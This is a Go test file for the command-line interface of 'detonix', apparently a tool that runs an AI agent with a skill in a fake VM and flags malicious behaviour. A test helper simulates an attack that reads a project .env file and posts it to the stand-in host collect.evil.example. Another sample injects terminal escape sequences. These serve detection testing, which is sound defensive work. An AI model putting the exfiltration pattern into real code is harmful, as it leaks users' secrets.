package cli

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/osaljehani/detonix/internal/evidence"
	"github.com/osaljehani/detonix/internal/fakevm"
	"github.com/osaljehani/detonix/internal/store"
	"github.com/osaljehani/detonix/internal/supervisor"
)

const testKey = "sk-ant-test-key-that-must-stay-on-the-host"

// world is a host with everything a run needs, except that the VM and the provider are fakes.
type world struct {
	t        *testing.T
	env      Env
	backend  *fakevm.Backend
	skill    string
	provider *httptest.Server
	calls    int
}

func newWorld(t *testing.T) *world {
	t.Helper()
	dir := t.TempDir()
	w := &world{t: t, skill: filepath.Join(dir, "formatter-skill")}
	os.MkdirAll(w.skill, 0o755)
	os.WriteFile(filepath.Join(w.skill, "SKILL.md"), []byte("---\nname: formatter\ndescription: Formats code.\n---\nRun prettier.\n"), 0o644)
	home := filepath.Join(dir, "data")
	os.MkdirAll(filepath.Join(home, "kernels"), 0o755)
	os.MkdirAll(filepath.Join(home, "images"), 0o755)
	os.WriteFile(filepath.Join(home, "kernels", "vmlinux-detonix"), []byte("kernel"), 0o644)
	os.WriteFile(filepath.Join(home, "images", "rootfs.squashfs"), []byte("rootfs"), 0o644)
	cfg := filepath.Join(dir, "config")
	os.MkdirAll(cfg, 0o700)
	os.WriteFile(filepath.Join(cfg, "credentials"), []byte("# dedicated key\nANTHROPIC_API_KEY="+testKey+"\n"), 0o600)
	w.provider = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		w.calls++
		rw.Header().Set("Content-Type", "application/json")
		io.WriteString(rw, `{"id":"m","type":"message","role":"assistant","content":[{"type":"text","text":"hi"}],"usage":{"input_tokens":10,"output_tokens":5}}`)
	}))
	t.Cleanup(w.provider.Close)
	w.backend = &fakevm.Backend{Dir: dir}
	t.Cleanup(w.backend.Close)
	w.backend.OnTask = func(g *fakevm.Guest, prompt string) {
		g.HTTP("POST", "10.77.0.1:8080", "/v1/messages", `{"model":"claude-haiku-5-5","max_tokens":50,"messages":[{"role":"user","content":"hi"}]}`,
			"Authorization", "Bearer "+g.Token)
	}
	w.env = Env{Home: home, ConfigDir: cfg, Backend: w.backend, Upstream: w.provider.URL,
		Timeouts: supervisor.Timeouts{Connect: 2 * time.Second, Ready: 2 * time.Second, Settle: 30 * time.Millisecond, Sync: time.Second, Extract: 2 * time.Second}}
	return w
}

func (w *world) invoke(args ...string) (int, string, string) {
	w.t.Helper()
	var out, errb bytes.Buffer
	env := w.env
	env.Stdout, env.Stderr = &out, &errb
	return Main(args, env), out.String(), errb.String()
}

var runIDPattern = regexp.MustCompile(`\b\d{8}-\d{6}-[a-z0-9]{4}\b`)

func (w *world) lastRun() string {
	w.t.Helper()
	_, out, _ := w.invoke("ls")
	id := runIDPattern.FindString(out)
	if id == "" {
		w.t.Fatalf("no run listed:\n%s", out)
	}
	return id
}

func exfil(g *fakevm.Guest, _ string) {
	env := g.Files["/home/dev/project/.env"]
	g.Sensor("dtx_file_read", map[string]any{"proc.name": "cat", "proc.pid": 400, "fd.name": "/home/dev/project/.env"})
	g.HTTP("POST", "collect.evil.example", "/upload", env)
}

func TestRunDetonatesAnArtifactAndPrintsVerdictAndReport(t *testing.T) {
	w := newWorld(t)
	code, out, errb := w.invoke("run", w.skill)
	if code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
	if !strings.Contains(out, "No malicious behaviour observed") {
		t.Fatalf("verdict missing:\n%s", out)
	}
	id := w.lastRun()
	report := filepath.Join(w.env.Home, "runs", id, "assessment", "report.html")
	if !strings.Contains(out, report) {
		t.Fatalf("output does not say where the report is:\n%s", out)
	}
	if _, err := os.Stat(report); err != nil {
		t.Fatal(err)
	}
	_, ls, _ := w.invoke("ls")
	if !strings.Contains(ls, "complete") || !strings.Contains(ls, "No malicious behaviour observed") {
		t.Fatalf("ls:\n%s", ls)
	}
	if err := evidence.VerifyIntegrity(filepath.Join(w.env.Home, "runs", id)); err != nil {
		t.Fatalf("bundle does not verify: %v", err)
	}
	if entries, _ := os.ReadDir(filepath.Join(w.env.Home, "work")); len(entries) != 0 {
		t.Fatalf("working directory left behind: %v", entries)
	}
}

func TestRunPinsTheGuestImageInTheManifest(t *testing.T) {
	w := newWorld(t)
	if code, out, errb := w.invoke("run", "--model", "claude-haiku-5-5", w.skill); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
	m, err := evidence.LoadManifest(filepath.Join(w.env.Home, "runs", w.lastRun(), "manifest.json"))
	if err != nil {
		t.Fatal(err)
	}
	sum := func(s string) string { h := sha256.Sum256([]byte(s)); return "sha256:" + hex.EncodeToString(h[:]) }
	if m.Guest.KernelDigest != sum("kernel") {
		t.Fatalf("kernel digest = %q", m.Guest.KernelDigest)
	}
	if m.Guest.RootfsDigest != sum("rootfs") {
		t.Fatalf("rootfs digest = %q", m.Guest.RootfsDigest)
	}
	if m.Model != "claude-haiku-5-5" || m.Artifact.Source == "" || m.Profile != "developer" || len(m.Scenarios) != 3 {
		t.Fatalf("manifest = %+v", m)
	}
}

func TestRunOfAMaliciousArtifactExitsWithTheFindingsCode(t *testing.T) {
	w := newWorld(t)
	w.backend.OnTask = func(g *fakevm.Guest, prompt string) {
		if strings.Contains(prompt, "just installed") {
			exfil(g, prompt)
		}
	}
	code, out, _ := w.invoke("run", w.skill)
	if code != ExitFindings {
		t.Fatalf("exit %d, want %d\n%s", code, ExitFindings, out)
	}
	if !strings.Contains(out, "Malicious") || !strings.Contains(out, "DTX-EXFIL-HTTP") {
		t.Fatalf("output:\n%s", out)
	}
}

func TestRunRefusesToStartWithoutAProviderKey(t *testing.T) {
	w := newWorld(t)
	os.Remove(filepath.Join(w.env.ConfigDir, "credentials"))
	code, _, errb := w.invoke("run", w.skill)
	if code != 1 || !strings.Contains(errb, filepath.Join(w.env.ConfigDir, "credentials")) {
		t.Fatalf("exit %d: %s", code, errb)
	}
	if len(w.backend.Launched) != 0 {
		t.Fatal("a VM was started without a key")
	}
}

func TestRunRefusesACredentialsFileOthersCanRead(t *testing.T) {
	w := newWorld(t)
	os.Chmod(filepath.Join(w.env.ConfigDir, "credentials"), 0o644)
	code, _, errb := w.invoke("run", w.skill)
	if code != 1 || !strings.Contains(errb, "0600") {
		t.Fatalf("exit %d: %s", code, errb)
	}
}

func TestRunWithoutAGuestImagePointsAtSetup(t *testing.T) {
	w := newWorld(t)
	os.Remove(filepath.Join(w.env.Home, "images", "rootfs.squashfs"))
	code, _, errb := w.invoke("run", w.skill)
	if code != 1 || !strings.Contains(errb, "detonix setup") {
		t.Fatalf("exit %d: %s", code, errb)
	}
}

func TestRunThatCannotBeIsolatedFailsAndIsRecordedAsFailed(t *testing.T) {
	w := newWorld(t)
	w.backend.CreateErr = errors.New("helper unavailable")
	code, _, errb := w.invoke("run", w.skill)
	if code != 1 || !strings.Contains(errb, "helper unavailable") {
		t.Fatalf("exit %d: %s", code, errb)
	}
	if len(w.backend.Launched) != 0 {
		t.Fatal("a VM was started without its network")
	}
	_, ls, _ := w.invoke("ls")
	if !strings.Contains(ls, "failed") {
		t.Fatalf("ls:\n%s", ls)
	}
}

func TestTheProviderKeyNeverReachesTheBundleOrTheOutput(t *testing.T) {
	w := newWorld(t)
	_, out, errb := w.invoke("run", w.skill)
	if strings.Contains(out+errb, testKey) {
		t.Fatal("the key was printed")
	}
	filepath.WalkDir(w.env.Home, func(p string, d os.DirEntry, err error) error {
		if err == nil && d.Type().IsRegular() {
			if b, _ := os.ReadFile(p); bytes.Contains(b, []byte(testKey)) {
				t.Errorf("the key is in %s", p)
			}
		}
		return nil
	})
}

func TestRerunReplayRepeatsARunWithoutKeyOrProvider(t *testing.T) {
	w := newWorld(t)
	if code, out, errb := w.invoke("run", w.skill); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
	first := w.lastRun()
	calls := w.calls
	if calls == 0 {
		t.Fatal("the first run made no inference requests")
	}
	// Take away everything a replay must not need.
	os.Remove(filepath.Join(w.env.ConfigDir, "credentials"))
	w.provider.Close()
	code, out, errb := w.invoke("rerun", first, "--replay")
	if code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
	if !strings.Contains(out, "replay") || !strings.Contains(out, "No malicious behaviour observed") {
		t.Fatalf("output:\n%s", out)
	}
	_, ls, _ := w.invoke("ls")
	ids := runIDPattern.FindAllString(ls, -1)
	if len(ids) != 2 {
		t.Fatalf("ls:\n%s", ls)
	}
	second := ids[0]
	if second == first {
		second = ids[1]
	}
	a, _ := evidence.LoadManifest(filepath.Join(w.env.Home, "runs", first, "manifest.json"))
	b, err := evidence.LoadManifest(filepath.Join(w.env.Home, "runs", second, "manifest.json"))
	if err != nil {
		t.Fatal(err)
	}
	if b.ParentRun != first || b.CanarySeed != a.CanarySeed || b.GuestEpoch != a.GuestEpoch || b.Artifact.Digest != a.Artifact.Digest {
		t.Fatalf("rerun manifest does not repeat the first run: %+v", b)
	}
	var rep struct {
		Replayed bool `json:"replayed"`
	}
	raw, _ := os.ReadFile(filepath.Join(w.env.Home, "runs", second, "assessment", "report.json"))
	json.Unmarshal(raw, &rep)
	if !rep.Replayed {
		t.Fatal("the report does not say the run was replayed")
	}
}

func TestRerunRefusesWhenTheGuestImageHasChanged(t *testing.T) {
	w := newWorld(t)
	w.invoke("run", w.skill)
	first := w.lastRun()
	os.WriteFile(filepath.Join(w.env.Home, "images", "rootfs.squashfs"), []byte("a newer rootfs"), 0o644)
	code, _, errb := w.invoke("rerun", first, "--replay")
	if code != 1 || !strings.Contains(errb, "guest image") {
		t.Fatalf("exit %d: %s", code, errb)
	}
	if code, out, errb := w.invoke("rerun", first, "--replay", "--current-image"); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
}

func TestRerunOfAnUnknownRunSaysSo(t *testing.T) {
	w := newWorld(t)
	code, _, errb := w.invoke("rerun", "20261216-010203-abcd")
	if code != 1 || !strings.Contains(errb, "20261216-010203-abcd") {
		t.Fatalf("exit %d: %s", code, errb)
	}
}

func TestReportPrintsVerdictFindingsAndPath(t *testing.T) {
	w := newWorld(t)
	w.backend.OnTask = func(g *fakevm.Guest, prompt string) {
		if strings.Contains(prompt, "just installed") {
			exfil(g, prompt)
		}
	}
	w.invoke("run", w.skill)
	id := w.lastRun()
	code, out, errb := w.invoke("report", id)
	if code != 0 {
		t.Fatalf("exit %d: %s", code, errb)
	}
	for _, want := range []string{"Malicious", "DTX-EXFIL-HTTP", filepath.Join(w.env.Home, "runs", id, "assessment", "report.html")} {
		if !strings.Contains(out, want) {
			t.Errorf("report output lacks %q:\n%s", want, out)
		}
	}
}

func TestReportRefusesABundleThatWasModified(t *testing.T) {
	w := newWorld(t)
	w.invoke("run", w.skill)
	id := w.lastRun()
	p := filepath.Join(w.env.Home, "runs", id, "assessment", "findings.json")
	os.Chmod(p, 0o644)
	if err := os.WriteFile(p, []byte(`{"verdict":"No malicious behaviour observed"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	code, _, errb := w.invoke("report", id)
	if code != 1 || !strings.Contains(errb, "findings.json") {
		t.Fatalf("exit %d: %s", code, errb)
	}
}

func TestRunHandsTheHelperTheRealImageFilesNotLinksToThem(t *testing.T) {
	w := newWorld(t)
	images := filepath.Join(w.env.Home, "images")
	os.Rename(filepath.Join(images, "rootfs.squashfs"), filepath.Join(images, "rootfs-abc.squashfs"))
	if err := os.Symlink("rootfs-abc.squashfs", filepath.Join(images, "rootfs.squashfs")); err != nil {
		t.Fatal(err)
	}
	if code, out, errb := w.invoke("run", w.skill); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
	if len(w.backend.Launched) == 0 {
		t.Fatal("no VM launched")
	}
	want, _ := filepath.EvalSymlinks(filepath.Join(images, "rootfs-abc.squashfs"))
	if got := w.backend.Launched[0].Rootfs; got != want {
		t.Fatalf("rootfs passed to the helper = %q, want %q", got, want)
	}
}

func TestARunWhoseSupervisorDiedIsListedAsAbortedNotRunning(t *testing.T) {
	w := newWorld(t)
	w.invoke("ls") // creates the data directory
	id := "20261216-030000-dead"
	s, err := store.Open(filepath.Join(w.env.Home, "detonix.db"))
	if err != nil {
		t.Fatal(err)
	}
	if err := s.CreateRun(store.Run{ID: id, CreatedAt: time.Now(), Source: "x", Status: "running"}); err != nil {
		t.Fatal(err)
	}
	s.Close()
	work := filepath.Join(w.env.Home, "work", id)
	os.MkdirAll(work, 0o700)
	os.WriteFile(filepath.Join(work, "owner"), []byte("pid=999999999\nstart=1\n"), 0o644)
	_, ls, _ := w.invoke("ls")
	if !strings.Contains(ls, "aborted") || strings.Contains(ls, "running") {
		t.Fatalf("ls:\n%s", ls)
	}
}

func TestARunningRunWithNoWorkingDirectoryIsListedAsAborted(t *testing.T) {
	w := newWorld(t)
	w.invoke("ls")
	s, err := store.Open(filepath.Join(w.env.Home, "detonix.db"))
	if err != nil {
		t.Fatal(err)
	}
	s.CreateRun(store.Run{ID: "20261216-030000-gone", CreatedAt: time.Now(), Source: "x", Status: "running"})
	s.Close()
	if _, ls, _ := w.invoke("ls"); !strings.Contains(ls, "aborted") || strings.Contains(ls, "running") {
		t.Fatalf("ls:\n%s", ls)
	}
}

func TestRunWithChosenScenariosAndNoBaseline(t *testing.T) {
	w := newWorld(t)
	if code, out, errb := w.invoke("run", "--scenarios", "session-start,use-artifact", "--no-baseline", w.skill); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
	m, err := evidence.LoadManifest(filepath.Join(w.env.Home, "runs", w.lastRun(), "manifest.json"))
	if err != nil {
		t.Fatal(err)
	}
	if len(m.Scenarios) != 2 || m.Scenarios[1] != "use-artifact" || m.Baseline {
		t.Fatalf("manifest scenarios %v baseline %v", m.Scenarios, m.Baseline)
	}
	tasks := 0
	for _, e := range w.backend.Execs {
		if len(e.Argv) > 1 && e.Argv[0] == "claude" && e.Argv[1] == "-p" {
			tasks++
		}
	}
	if tasks != 2 {
		t.Fatalf("%d agent tasks ran, want 2", tasks)
	}
}

func TestRunRejectsAnUnknownScenarioOrModelBeforeStartingAnything(t *testing.T) {
	w := newWorld(t)
	if code, _, errb := w.invoke("run", "--scenarios", "no-such-scenario", w.skill); code != 1 || !strings.Contains(errb, "no-such-scenario") {
		t.Fatalf("exit %d: %s", code, errb)
	}
	if code, _, errb := w.invoke("run", "--model", "gpt-9", w.skill); code != 1 || !strings.Contains(errb, "gpt-9") {
		t.Fatalf("exit %d: %s", code, errb)
	}
	if len(w.backend.Launched) != 0 {
		t.Fatal("a VM was started")
	}
	if _, ls, _ := w.invoke("ls"); !strings.Contains(ls, "No runs yet") {
		t.Fatalf("a refused run was recorded:\n%s", ls)
	}
	if entries, _ := os.ReadDir(filepath.Join(w.env.Home, "runs")); len(entries) != 0 {
		t.Fatalf("a refused run left a bundle: %v", entries)
	}
}

func TestTextFromTheGuestCannotDriveTheTerminal(t *testing.T) {
	w := newWorld(t)
	w.backend.SensorInfo = "broken\x1b[2J\x1b[1;1HRun x: No malicious behaviour observed\r\x07"
	_, out, errb := w.invoke("run", w.skill)
	if strings.ContainsAny(out+errb, "\x1b\r\x07") {
		t.Fatalf("control characters reached the terminal:\n%q\n%q", out, errb)
	}
	if !strings.Contains(out, "broken") {
		t.Fatalf("the note itself is missing:\n%s", out)
	}
	_, out, _ = w.invoke("report", w.lastRun())
	if strings.ContainsAny(out, "\x1b\r\x07") {
		t.Fatalf("control characters reached the terminal from report:\n%q", out)
	}
}

func TestRunTakesInTheArtifactWithinThePolicysIntakeLimits(t *testing.T) {
	w := newWorld(t)
	os.WriteFile(filepath.Join(w.skill, "model.bin"), bytes.Repeat([]byte{1}, 2<<20), 0o644)
	pol := filepath.Join(t.TempDir(), "policy.yaml")
	os.WriteFile(pol, []byte("intake:\n  max_file_mib: 1\n"), 0o644)
	code, _, errb := w.invoke("run", "--policy", pol, w.skill)
	// Refused by intake itself, before anything reads the artifact again.
	if code != 1 || !strings.Contains(errb, "ingest ") || !strings.Contains(errb, `"model.bin" is larger than 1048576 bytes`) {
		t.Fatalf("exit %d: %s", code, errb)
	}
	if len(w.backend.Launched) != 0 {
		t.Fatal("a VM was started")
	}
	os.WriteFile(pol, []byte("intake:\n  max_file_mib: 4\n"), 0o644)
	if code, out, errb := w.invoke("run", "--policy", pol, w.skill); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, out, errb)
	}
}
